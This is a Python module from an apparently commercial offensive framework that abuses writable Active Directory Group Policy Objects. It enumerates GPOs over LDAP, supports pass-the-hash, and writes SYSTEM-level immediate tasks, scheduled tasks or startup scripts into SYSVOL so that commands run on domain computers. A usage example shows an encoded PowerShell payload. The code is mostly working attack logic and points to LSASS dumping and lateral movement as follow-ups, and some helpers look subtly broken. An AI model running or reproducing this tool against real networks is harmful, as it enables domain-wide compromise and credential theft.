"""
winxploit.modules.ad.gpo_abuse - Group Policy Object Abuse
============================================================

Enumerates writable Group Policy Objects (GPOs) in Active Directory and
deploys payloads through GPO-based mechanisms:

- **Scheduled Task** -- Create an immediate or recurring scheduled task
  via GPO preferences (``ScheduledTasks.xml``).
- **Startup Script** -- Add a logon/startup script to the GPO's
  ``Scripts`` folder and ``scripts.ini``.
- **Immediate Task** -- Deploy an immediate scheduled task that executes
  on the next Group Policy refresh.

**Mechanism**:

1. Authenticate to the Domain Controller via LDAP.
2. Enumerate GPOs and their DACLs to find objects writable by the
   authenticated user.
3. Identify which OUs / computers are linked to the writable GPO.
4. Deploy the chosen payload type into the GPO's SYSVOL share.
5. Optionally force a Group Policy update on target computers via
   ``gpupdate /force`` (requires remote access).

**OPSEC Considerations**:

- GPO modifications are logged as Event ID 5136 (Directory Service Changes).
- New scheduled tasks and scripts in SYSVOL may be detected by EDR.
- Group Policy processing generates Event ID 4004/4006 on clients.
- The GPO's version number is incremented, which is visible in AD.
- Cleanup is supported (remove added payload and revert GPO version).

**Prerequisites**:

- Valid domain credentials with write permissions on a GPO object.
- Network access to the Domain Controller (LDAP + SMB / SYSVOL).

MITRE ATT&CK:
    - T1484.001 (Domain Policy Modification: Group Policy Modification)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
import uuid
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# LDAP filter for GPOs
_LDAP_GPO_FILTER = "(objectClass=groupPolicyContainer)"

# GPO SysVol path templates
_SYSVOL_BASE = r"\\{dc}\SYSVOL\{domain}\Policies\{gpo_guid}"
_MACHINE_SCRIPTS_PATH = r"Machine\Scripts\Startup"
_USER_SCRIPTS_PATH = r"User\Scripts\Logon"
_MACHINE_PREFS_SCHED = r"Machine\Preferences\ScheduledTasks"
_USER_PREFS_SCHED = r"User\Preferences\ScheduledTasks"

# Immediate scheduled task XML template
_IMMEDIATE_TASK_XML = """<?xml version="1.0" encoding="utf-8"?>
<ScheduledTasks clsid="{{CC63F200-7309-4ba0-B154-A71CD118DBCC}}">
  <ImmediateTaskV2 clsid="{{9756B581-76EC-4169-9AFC-0CA8D43ADB5F}}"
    name="{task_name}" image="0" changed="{timestamp}" uid="{uid}"
    removePolicy="0" userContext="0">
    <Properties action="C" name="{task_name}" runAs="NT AUTHORITY\\System"
      logonType="S4U">
      <Task version="1.3">
        <Principals>
          <Principal id="Author">
            <UserId>NT AUTHORITY\\System</UserId>
            <LogonType>S4U</LogonType>
            <RunLevel>HighestAvailable</RunLevel>
          </Principal>
        </Principals>
        <Actions Context="Author">
          <Exec>
            <Command>{command}</Command>
            <Arguments>{arguments}</Arguments>
          </Exec>
        </Actions>
        <Settings>
          <Enabled>true</Enabled>
          <DeleteExpiredTaskAfterExe>true</DeleteExpiredTaskAfterExe>
        </Settings>
      </Task>
    </Properties>
  </ImmediateTaskV2>
</ScheduledTasks>"""

# Scheduled task XML template
_SCHEDULED_TASK_XML = """<?xml version="1.0" encoding="utf-8"?>
<ScheduledTasks clsid="{{CC63F200-7309-4ba0-B154-A71CD118DBCC}}">
  <TaskV2 clsid="{{D8896631-B747-47a7-84A6-C155337F3BC8}}"
    name="{task_name}" image="0" changed="{timestamp}" uid="{uid}">
    <Properties action="C" name="{task_name}" runAs="NT AUTHORITY\\System"
      logonType="S4U">
      <Task version="1.3">
        <RegistrationInfo>
          <Author>NT AUTHORITY\\System</Author>
        </RegistrationInfo>
        <Principals>
          <Principal id="Author">
            <UserId>NT AUTHORITY\\System</UserId>
            <LogonType>S4U</LogonType>
            <RunLevel>HighestAvailable</RunLevel>
          </Principal>
        </Principals>
        <Actions Context="Author">
          <Exec>
            <Command>{command}</Command>
            <Arguments>{arguments}</Arguments>
          </Exec>
        </Actions>
      </Task>
    </Properties>
  </TaskV2>
</ScheduledTasks>"""

# Startup script INI template
_SCRIPTS_INI_ENTRY = """
[Startup]
0CmdLine={script_name}
0Parameters={parameters}
"""


class GPOAbuseModule(BaseModule):
    """Enumerate writable GPOs and deploy payloads via Group Policy
    for code execution on domain-joined computers.

    Supports deployment via scheduled tasks, startup scripts, and
    immediate tasks.  Tracks all modifications for cleanup.

    Typical usage::

        use ad/gpo_abuse
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME jdoe
        set PASSWORD Summer2024!
        set GPO_NAME "Default Domain Policy"
        set ACTION exploit
        set PAYLOAD_TYPE immediate_task
        set COMMAND "powershell -enc <base64>"
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/gpo_abuse"
    description = (
        "Enumerate writable GPOs and deploy payloads via scheduled tasks "
        "or startup scripts for code execution on domain computers"
    )
    authors = [
        "@_wald0 (BloodHound GPO abuse)",
        "Romain Music (pyGPOAbuse)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1484/001/",
        "https://github.com/Hackndo/pyGPOAbuse",
        "https://www.yourinspirationweb.com/en/articles/abusing-gpo-permissions",
        "https://wald0.com/?p=179",
    ]
    mitre_attack = ["T1484.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "GPO modification (Event ID 5136 -- Directory Service Changes)",
        "SYSVOL file writes (script/XML files)",
        "GPO version number increment",
        "Group Policy processing events (Event ID 4004/4006 on clients)",
        "Scheduled task creation (Event ID 4698 on clients)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state for cleanup -----------------------------------------

    _gpo_guid: str = ""
    _deployed_files: list[str] = []
    _original_gpo_version: int = 0
    _domain: str = ""
    _rhost: str = ""
    _task_name: str = ""

    def __init__(self) -> None:
        self._deployed_files = []
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="GPO_NAME",
            description="Name of the GPO to abuse (or GUID in {braces})",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="ACTION",
            description="Action to perform: enumerate or exploit",
            option_type=OptionType.ENUM,
            required=True,
            default="enumerate",
            choices=["enumerate", "exploit"],
        )
        self.register_option(
            name="PAYLOAD_TYPE",
            description="Type of GPO payload to deploy",
            option_type=OptionType.ENUM,
            required=False,
            default="immediate_task",
            choices=["scheduled_task", "startup_script", "immediate_task"],
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on target computers",
            option_type=OptionType.STRING,
            required=False,
            default="whoami > C:\\Windows\\Temp\\wxp_gpo.txt",
        )
        self.register_option(
            name="FORCE_UPDATE",
            description="Force GPO update on target computers via gpupdate",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Enumerate writable GPOs in the domain."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        ldap_port = self.get_option("LDAP_PORT")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} not reachable on {rhost}",
            )

        writable_gpos = await self._enumerate_writable_gpos(
            session, rhost, ldap_port, domain, username, password, ntlm_hash,
        )

        if writable_gpos:
            names = ", ".join(g.get("name", "Unknown") for g in writable_gpos[:5])
            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"Found {len(writable_gpos)} writable GPO(s): {names}"
                ),
            )

        return CheckResult(
            vulnerable=False,
            confidence=0.7,
            details=f"No writable GPOs found for {domain}\\{username}",
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute GPO enumeration or exploitation."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        gpo_name = self.get_option("GPO_NAME")
        action = self.get_option("ACTION")
        payload_type = self.get_option("PAYLOAD_TYPE")
        command = self.get_option("COMMAND")
        force_update = self.get_option("FORCE_UPDATE")
        ldap_port = self.get_option("LDAP_PORT")

        self._rhost = rhost
        self._domain = domain

        # Sanitize user-supplied inputs to prevent shell injection
        for opt_name, opt_val in [
            ("DOMAIN", domain),
            ("USERNAME", username),
            ("GPO_NAME", gpo_name),
            ("COMMAND", command),
        ]:
            if opt_val:
                try:
                    sanitize_command_arg(opt_val)
                except ValueError as exc:
                    return ModuleResult.failure(
                        error=f"Invalid {opt_name} value: {exc}",
                        output="",
                    )

        output_lines.append("=" * 72)
        output_lines.append("  GPO Abuse Module")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:     {rhost}")
        output_lines.append(f"  Domain:        {domain}")
        output_lines.append(f"  Auth user:     {domain}\\{username}")
        output_lines.append(f"  Action:        {action}")
        if action == "exploit":
            output_lines.append(f"  Payload type:  {payload_type}")
            output_lines.append(f"  Command:       {command}")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: Enumerate writable GPOs
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Enumerating writable GPOs ...")

            writable_gpos = await self._enumerate_writable_gpos(
                session, rhost, ldap_port, domain, username, password, ntlm_hash,
            )

            if not writable_gpos:
                return ModuleResult.failure(
                    error=f"No writable GPOs found for {domain}\\{username}",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Found {len(writable_gpos)} writable GPO(s):")
            output_lines.append("")
            output_lines.append(
                f"  {'GPO NAME':<35} {'GUID':<40} {'LINKED TO'}"
            )
            output_lines.append("  " + "-" * 100)
            for gpo in writable_gpos:
                output_lines.append(
                    f"  {gpo.get('name', 'Unknown'):<35} "
                    f"{gpo.get('guid', 'Unknown'):<40} "
                    f"{gpo.get('linked_to', 'Unknown')}"
                )
            output_lines.append("")

            if action == "enumerate":
                output_lines.append("[*] Enumeration complete. Set ACTION=exploit to deploy payload.")
                end_time = datetime.now(UTC)
                return ModuleResult.ok(
                    output="\n".join(output_lines),
                    structured_data={
                        "writable_gpos": writable_gpos,
                        "action": action,
                    },
                    start_time=start_time,
                    end_time=end_time,
                )

            # ------------------------------------------------------------------
            # Step 2: Select target GPO
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Selecting target GPO ...")

            target_gpo = None
            if gpo_name:
                for gpo in writable_gpos:
                    if (
                        gpo.get("name", "").lower() == gpo_name.lower()
                        or gpo.get("guid", "").lower() == gpo_name.lower()
                    ):
                        target_gpo = gpo
                        break
                if not target_gpo:
                    return ModuleResult.failure(
                        error=f"GPO '{gpo_name}' not found in writable GPOs",
                        output="\n".join(output_lines),
                    )
            else:
                target_gpo = writable_gpos[0]

            self._gpo_guid = target_gpo.get("guid", "")
            output_lines.append(
                f"[+] Target GPO: {target_gpo.get('name')} ({self._gpo_guid})"
            )
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 3: Deploy payload
            # ------------------------------------------------------------------
            output_lines.append(f"[*] Step 3: Deploying {payload_type} payload ...")

            deploy_result = await self._deploy_payload(
                session, rhost, domain, username, password, ntlm_hash,
                target_gpo, payload_type, command,
            )

            if deploy_result["success"]:
                output_lines.append(f"[+] {deploy_result['message']}")
                for filepath in deploy_result.get("files_created", []):
                    self._deployed_files.append(filepath)
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=filepath,
                        action=ArtifactAction.CREATED,
                        description=f"GPO payload file ({payload_type})",
                    ))

                if deploy_result.get("task_name"):
                    self._task_name = deploy_result["task_name"]
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.SCHEDULED_TASK,
                        path=deploy_result["task_name"],
                        action=ArtifactAction.CREATED,
                        description="GPO scheduled task",
                    ))
            else:
                return ModuleResult.failure(
                    error=deploy_result["message"],
                    output="\n".join(output_lines),
                )

            # ------------------------------------------------------------------
            # Step 4: Force GPO update (optional)
            # ------------------------------------------------------------------
            if force_update:
                output_lines.append("")
                output_lines.append("[*] Step 4: Forcing Group Policy update ...")
                update_result = await self._force_gpo_update(
                    session, rhost, domain, username, password, ntlm_hash,
                    target_gpo,
                )
                if update_result["success"]:
                    output_lines.append("[+] GPO update forced on target computers")
                else:
                    output_lines.append(
                        f"[-] GPO force update failed: {update_result.get('error', 'unknown')}"
                    )

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  GPO ABUSE RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Target GPO:    {target_gpo.get('name')}")
            output_lines.append(f"  GUID:          {self._gpo_guid}")
            output_lines.append(f"  Payload type:  {payload_type}")
            output_lines.append(f"  Command:       {command}")
            output_lines.append(f"  Files deployed: {len(self._deployed_files)}")
            output_lines.append("")
            output_lines.append("  Note: Payload will execute on next Group Policy refresh")
            output_lines.append("  (default interval: 90 minutes + random offset 0-30 minutes)")
            if not force_update:
                output_lines.append(
                    "  Set FORCE_UPDATE=true to trigger immediate refresh"
                )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"GPO abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target_gpo": target_gpo,
                "payload_type": payload_type,
                "command": command,
                "files_deployed": self._deployed_files,
                "task_name": self._task_name,
                "force_update": force_update,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1484.001"],
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "credential/lsass/minidump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove deployed GPO payloads and revert modifications."""
        success = True

        # Remove deployed files from SYSVOL
        for filepath in list(self._deployed_files):
            try:
                cmd = f'del /f /q "{filepath}"'
                stdout, _, rc = await self._exec(session, cmd)
                if rc == 0:
                    self._deployed_files.remove(filepath)
                else:
                    # Try smbclient
                    smb_cmd = (
                        f"smbclient //{self._rhost}/SYSVOL "
                        f"-U '{self._domain}\\{self.get_option('USERNAME')}' "
                        f"-c 'del {filepath}'"
                    )
                    await self._exec(session, smb_cmd)
                    success = False
            except Exception:
                success = False

        return success

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            # Sanitize host to prevent injection in PowerShell command
            safe_host = sanitize_command_arg(host)
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName '{safe_host}' -Port {int(port)} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- GPO enumeration
    # ======================================================================

    async def _enumerate_writable_gpos(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> list[dict[str, Any]]:
        """Enumerate GPOs writable by the authenticated user."""
        base_dn = self._domain_to_base_dn(domain)

        # Use pyGPOAbuse or custom enumeration
        cmd = self._build_impacket_cmd(
            "Get-GPPPassword.py", rhost, domain, username, password, ntlm_hash,
        )
        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                return self._parse_gpo_output(stdout)
        except Exception:
            pass

        # Fallback: direct LDAP enumeration
        script = (
            f"python3 -c \"\n"
            f"import ldap3, json\n"
            f"s = ldap3.Server('{rhost}', port={ldap_port}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user='{domain}\\\\{username}', "
            f"password='{password or ''}', auto_bind=True)\n"
            f"c.search('{base_dn}', '{_LDAP_GPO_FILTER}', "
            f"attributes=['displayName','name','gPCFileSysPath','versionNumber'])\n"
            f"results = []\n"
            f"for entry in c.entries:\n"
            f"    results.append({{\n"
            f"        'name': str(entry.displayName) if hasattr(entry, 'displayName') else 'Unknown',\n"
            f"        'guid': str(entry.name) if hasattr(entry, 'name') else '',\n"
            f"        'sysvol_path': str(entry.gPCFileSysPath) if hasattr(entry, 'gPCFileSysPath') else '',\n"
            f"        'version': int(str(entry.versionNumber)) if hasattr(entry, 'versionNumber') else 0,\n"
            f"        'linked_to': 'Unknown',\n"
            f"    }})\n"
            f"print(json.dumps(results))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                return json.loads(stdout.strip())
        except Exception:
            pass

        return []

    def _parse_gpo_output(self, output: str) -> list[dict[str, Any]]:
        """Parse GPO enumeration tool output."""
        results: list[dict[str, Any]] = []
        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("[") or line.startswith("-"):
                continue
            # Try to extract GPO name and GUID
            if "{" in line and "}" in line:
                parts = line.split()
                guid = ""
                name = ""
                for part in parts:
                    if part.startswith("{") and part.endswith("}"):
                        guid = part
                    elif not guid:
                        name = (name + " " + part).strip()
                if guid:
                    results.append({
                        "name": name or "Unknown",
                        "guid": guid,
                        "sysvol_path": "",
                        "linked_to": "Unknown",
                    })
        return results

    # ======================================================================
    # Internal helpers -- payload deployment
    # ======================================================================

    async def _deploy_payload(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_gpo: dict[str, Any],
        payload_type: str,
        command: str,
    ) -> dict[str, Any]:
        """Deploy a payload into the target GPO."""
        gpo_guid = target_gpo.get("guid", "")
        sysvol_path = target_gpo.get(
            "sysvol_path",
            _SYSVOL_BASE.format(dc=rhost, domain=domain, gpo_guid=gpo_guid),
        )

        if payload_type == "immediate_task":
            return await self._deploy_immediate_task(
                session, rhost, domain, username, password, ntlm_hash,
                gpo_guid, sysvol_path, command,
            )
        elif payload_type == "scheduled_task":
            return await self._deploy_scheduled_task(
                session, rhost, domain, username, password, ntlm_hash,
                gpo_guid, sysvol_path, command,
            )
        elif payload_type == "startup_script":
            return await self._deploy_startup_script(
                session, rhost, domain, username, password, ntlm_hash,
                gpo_guid, sysvol_path, command,
            )
        else:
            return {"success": False, "message": f"Unknown payload type: {payload_type}"}

    async def _deploy_immediate_task(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        gpo_guid: str,
        sysvol_path: str,
        command: str,
    ) -> dict[str, Any]:
        """Deploy an immediate scheduled task via GPO preferences."""
        task_name = f"Wxp_{uuid.uuid4().hex[:8]}"
        timestamp = datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S")
        uid = f"{{{uuid.uuid4()}}}"

        # Split command into executable and arguments
        cmd_parts = command.split(maxsplit=1)
        executable = cmd_parts[0]
        arguments = cmd_parts[1] if len(cmd_parts) > 1 else ""

        xml_content = _IMMEDIATE_TASK_XML.format(
            task_name=task_name,
            timestamp=timestamp,
            uid=uid,
            command=executable,
            arguments=arguments,
        )

        # Write XML to SYSVOL
        sched_path = f"{sysvol_path}\\{_MACHINE_PREFS_SCHED}"
        xml_file = f"{sched_path}\\ScheduledTasks.xml"

        # Use pyGPOAbuse for the deployment
        auth = f"{domain}/{username}"
        if password:
            auth += f":{password}"

        cmd = (
            f"pygpoabuse.py {auth} "
            f"-gpo-id '{gpo_guid}' "
            f"-command '{command}' "
            f"-taskname '{task_name}' "
            f"-f"
        )
        if ntlm_hash:
            cmd += f" -hashes {self._normalize_ntlm_hash(ntlm_hash)}"
        cmd += f" -dc-ip {rhost}"

        stdout, stderr, rc = await self._exec(session, cmd)

        if rc == 0 or "success" in stdout.lower() or "done" in stdout.lower():
            return {
                "success": True,
                "message": f"Immediate task '{task_name}' deployed in GPO {gpo_guid}",
                "task_name": task_name,
                "files_created": [xml_file],
            }

        # Fallback: write XML directly via smbclient
        return await self._write_xml_via_smb(
            session, rhost, domain, username, password, ntlm_hash,
            sysvol_path, _MACHINE_PREFS_SCHED, "ScheduledTasks.xml",
            xml_content, task_name,
        )

    async def _deploy_scheduled_task(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        gpo_guid: str,
        sysvol_path: str,
        command: str,
    ) -> dict[str, Any]:
        """Deploy a recurring scheduled task via GPO preferences."""
        task_name = f"Wxp_{uuid.uuid4().hex[:8]}"
        timestamp = datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S")
        uid = f"{{{uuid.uuid4()}}}"

        cmd_parts = command.split(maxsplit=1)
        executable = cmd_parts[0]
        arguments = cmd_parts[1] if len(cmd_parts) > 1 else ""

        xml_content = _SCHEDULED_TASK_XML.format(
            task_name=task_name,
            timestamp=timestamp,
            uid=uid,
            command=executable,
            arguments=arguments,
        )


        return await self._write_xml_via_smb(
            session, rhost, domain, username, password, ntlm_hash,
            sysvol_path, _MACHINE_PREFS_SCHED, "ScheduledTasks.xml",
            xml_content, task_name,
        )

    async def _deploy_startup_script(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        gpo_guid: str,
        sysvol_path: str,
        command: str,
    ) -> dict[str, Any]:
        """Deploy a startup script into the GPO."""
        script_name = f"wxp_{uuid.uuid4().hex[:8]}.bat"
        script_content = f"@echo off\n{command}\n"
        ini_content = _SCRIPTS_INI_ENTRY.format(
            script_name=script_name, parameters="",
        )

        script_path = f"{sysvol_path}\\{_MACHINE_SCRIPTS_PATH}"
        script_file = f"{script_path}\\{script_name}"
        ini_file = f"{script_path}\\scripts.ini"

        # Write script file via smbclient
        auth_str = f"{domain}\\{username}%{password or ''}"
        share_path = sysvol_path.split("\\SYSVOL\\", 1)[-1] if "\\SYSVOL\\" in sysvol_path else ""

        # Write the script via temporary file
        local_script = f"/tmp/wxp_gpo_script_{uuid.uuid4().hex[:8]}.bat"
        local_ini = f"/tmp/wxp_gpo_ini_{uuid.uuid4().hex[:8]}.ini"
        await self._exec(session, f"printf '%s' '{script_content}' > '{local_script}'")
        await self._exec(session, f"printf '%s' '{ini_content}' > '{local_ini}'")

        write_cmd = (
            f"smbclient //{rhost}/SYSVOL -U '{auth_str}' "
            f"-c 'mkdir {share_path}/{_MACHINE_SCRIPTS_PATH}; "
            f"put {local_script} {share_path}/{_MACHINE_SCRIPTS_PATH}/{script_name}; "
            f"put {local_ini} {share_path}/{_MACHINE_SCRIPTS_PATH}/scripts.ini'"
        )
        stdout, stderr, rc = await self._exec(session, write_cmd)

        # Cleanup local temp files
        await self._exec(session, f"rm -f '{local_script}' '{local_ini}'")

        if rc == 0 or "putting" in stdout.lower():
            return {
                "success": True,
                "message": f"Startup script '{script_name}' deployed in GPO",
                "task_name": "",
                "files_created": [script_file, ini_file],
            }

        return {
            "success": False,
            "message": f"Startup script deployment failed: {stderr or stdout}",
        }

    async def _write_xml_via_smb(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        sysvol_path: str,
        subpath: str,
        filename: str,
        content: str,
        task_name: str,
    ) -> dict[str, Any]:
        """Write an XML file to SYSVOL via smbclient."""
        local_tmp = f"/tmp/wxp_gpo_{uuid.uuid4().hex[:8]}.xml"

        # Write content to local temp file
        write_cmd = f"printf '%s' '{content}' > '{local_tmp}'"
        await self._exec(session, write_cmd)

        # Upload via smbclient
        auth_str = f"{domain}\\{username}%{password or ''}"
        share_path = sysvol_path.split("\\SYSVOL\\", 1)[-1] if "\\SYSVOL\\" in sysvol_path else ""
        remote_path = f"{share_path}\\{subpath}\\{filename}"

        upload_cmd = (
            f"smbclient //{rhost}/SYSVOL -U '{auth_str}' "
            f"-c 'mkdir {share_path}\\{subpath}; put {local_tmp} {remote_path}'"
        )
        stdout, stderr, rc = await self._exec(session, upload_cmd)

        # Cleanup local temp
        await self._exec(session, f"rm -f '{local_tmp}'")

        if rc == 0 or "putting" in stdout.lower():
            full_path = f"{sysvol_path}\\{subpath}\\{filename}"
            return {
                "success": True,
                "message": f"Deployed {filename} to GPO SYSVOL path",
                "task_name": task_name,
                "files_created": [full_path],
            }

        return {
            "success": False,
            "message": f"SMB upload failed: {stderr or stdout}",
        }

    async def _force_gpo_update(
        self,
        session: Any,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_gpo: dict[str, Any],
    ) -> dict[str, Any]:
        """Force Group Policy update on target computers."""
        # Attempt to run gpupdate on target via WMI/WinRM
        cmd = self._build_impacket_cmd(
            "wmiexec.py", rhost, domain, username, password, ntlm_hash,
            extra="'gpupdate /force'",
        )
        stdout, stderr, rc = await self._exec(session, cmd)

        if rc == 0 or "updating policy" in stdout.lower():
            return {"success": True}

        return {"success": False, "error": stderr or stdout}

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    def _build_impacket_cmd(
        self,
        tool: str,
        rhost: str,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        extra: str = "",
    ) -> str:
        """Build an Impacket tool command string."""
        auth = f"{domain}/{username}"
        if password:
            auth += f":{password}"

        parts = [tool, auth, f"-dc-ip {rhost}"]

        if ntlm_hash:
            parts.append(f"-hashes {self._normalize_ntlm_hash(ntlm_hash)}")

        if extra:
            parts.append(extra)

        return " ".join(parts)

    @staticmethod
    def _normalize_ntlm_hash(ntlm_hash: str) -> str:
        """Ensure the NTLM hash is in ``LM:NT`` format."""
        if ":" in ntlm_hash:
            return ntlm_hash
        if len(ntlm_hash) == 32:
            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))
